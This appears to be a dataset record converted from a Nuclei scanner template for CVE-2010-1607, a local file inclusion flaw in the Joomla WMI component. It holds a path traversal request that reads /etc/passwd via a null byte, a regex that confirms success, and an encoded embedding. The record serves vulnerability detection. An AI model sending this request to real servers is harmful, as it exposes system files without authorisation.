# Slot: c8b3a9ee2f76abfb
## Domain
security/nuclei/medium

## Invariant
Joomla! Component WMI 1.5.0 - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, paysyspro, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1607.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_wmi&controller=../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6ucAAyny9gP99QsACwX+/vgJ+gUE/Bf++AH99AfHBfoDCgkG9PTyB/0C//3n9w0GCwUT7PgSC/gVEPIPAwnGHAAMAu/0AOsBCyENBwUA9gLzBPcE/hL7Gg799+EZA+77B/nzf+b+Au4LDfvxCPwNBf7hAur69f4HCvwWAAkMBQ4RFO0MBAEE/gAFFPz3++bvAQ7sC/nv9STtHPwBCwX+Cwfn/jbv2/MPDAL4EQnw/gsFKwQJ9ALyFPry8uvy/uj2+QQUBvP4ENomFwAQ5foD9QL27xISBd8R7hUmBPb58pUA+AHm5v0O6wsVDe7n+AAZ+O0HA/vzGRAGMgcG7wsYBer+8e0PCwwF/gLmCf0F9gj5+AL4Fhjy/v73ARUFCfAH+w/7IfXxGAb0BBD6/gQFCvYJCP4O8/wQB//v7PcO9KkDEQbt/wDb6AH/Avr8+goCDx7p/A4/Ee4GAPoBAvYLGAwK/AgA//rrEeYB9uYB+AgAGwAL/AsCB+n3Awn8CQfk

## Metadata
- source: marked
- severity: medium
